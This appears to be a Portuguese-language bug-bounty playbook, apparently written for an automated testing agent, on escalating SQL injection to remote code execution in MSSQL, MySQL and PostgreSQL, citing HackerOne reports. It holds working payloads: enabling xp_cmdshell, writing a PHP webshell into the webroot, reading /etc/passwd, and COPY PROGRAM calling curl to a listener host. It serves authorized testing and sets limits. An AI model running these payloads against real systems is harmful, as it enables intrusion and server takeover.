---
title: SQLi — Stacked queries, escrita de arquivo e RCE
tags: [sqli, stacked, xp-cmdshell, into-outfile, copy-program, load-file, rce, mssql, mysql, postgres]
upstream: hexbrainai.com (HackerOne #592400 Starbucks xp_cmdshell, #816254 QIWI, #1104120 QIWI, #1842674 Krisp SQLi+deserialization)
---

# SQLi — stacked queries, escrita de arquivo e RCE

> SQLi escala para **RCE** quando o banco permite executar comando
> (`xp_cmdshell`, `COPY PROGRAM`), escrever arquivo (webroot/`authorized_keys`), ou
> ler arquivo com credencial. A prova é o **comando executado**, não o erro.

## Quando usar

- A SQLi está confirmada e o DB é MSSQL/MySQL/PostgreSQL.
- O usuário do DB tem privilégio (`sysadmin`, `FILE`, `pg_execute_server_program`).
- Você quer o elo final de RCE (ver `rce-sqli-traversal-e-ssrf-to-rce`).

## 1. MSSQL: `xp_cmdshell` (Starbucks #592400)

```sql
'; EXEC sp_configure 'show advanced options',1; RECONFIGURE;--
'; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;--
'; EXEC xp_cmdshell 'ping -n 1 LISTENER';--
```

Starbucks #592400: blind SQLi em serviço WSDL → `xp_cmdshell` → RCE (award
Critical mesmo sendo test instance, porque rodava em produção). Use `ping`
(inofensivo) para provar.

## 2. MySQL: escrita de arquivo / webshell

```sql
' UNION SELECT '<?php system($_GET[c]); ?>' INTO OUTFILE '/var/www/html/s.php'-- -
' UNION SELECT LOAD_FILE('/etc/passwd')-- -
```

Requer `FILE` e `secure_file_priv` permitindo o path. Depois acesse o arquivo
(`?c=id`) — ver `rce-file-upload-webshell`.

## 3. PostgreSQL: `COPY PROGRAM`

```sql
'; COPY (SELECT '') TO PROGRAM 'curl https://LISTENER/rce93471';--
'; CREATE TABLE x(c text); COPY x FROM PROGRAM 'id';--
```

Requer superuser/`pg_execute_server_program`. Prova por OOB (callback) ou leitura
do resultado.

## 4. Stacked queries por dialeto

| Dialeto | Stacked | Exec comando |
|---|---|---|
| MSSQL | sim (`;`) | `xp_cmdshell` |
| PostgreSQL | sim (em algumas libs) | `COPY PROGRAM` |
| MySQL | **não** por padrão (multi-statements off) | `INTO OUTFILE`/UDF |
| Oracle | não | `dbms_scheduler`/Java |

Se o driver não permite stacked, use UNION/OOB em vez de `;`.

## 5. Cadeia com deserialization

Krisp #1842674: SQLi + desserialização insegura → RCE. A SQLi injetava objeto
que o backend desserializava. Ver `rce-deserialization`.

## 6. Confirmar

| Prova | Como |
|---|---|
| xp_cmdshell | `ping`/`whoami` no retorno ou OOB |
| INTO OUTFILE | arquivo servido/executado |
| COPY PROGRAM | callback / tabela com saída |
| LOAD_FILE | conteúdo de arquivo |

## Evidência mínima (`record_finding`)

- `endpoint` + payload stacked/escrita.
- `evidence`: saída de comando (ou arquivo servido com `?c=id`) / callback.
- `control_evidence`: o mesmo sem o comando (só a SQLi) e o privilégio do DB.
- `impact`: usuário/host do processo do DB.

## Cobertura (`record_coverage`)

- `stacked` — `;` permitido?
- `xp_cmdshell` — habilitado?
- `outfile` — escrita permitida?
- `copy-program` — superuser?
- `rce` — comando confirmado?

## Falsos positivos e kill signals

- `xp_cmdshell` desabilitado (sem `sysadmin`).
- `secure_file_priv` bloqueia o path.
- `COPY PROGRAM` negado (não superuser).
- Arquivo escrito em diretório **não servido** → sem execução.
- Erro de permissão sem efeito.

## Orçamento e parada

- Prove o elo com `ping`/arquivo de canário; não instale backdoor.
- Não habilite `xp_cmdshell` em produção de terceiros sem autorização.
- Se não há privilégio, registre a SQLi e pare no nível dela.
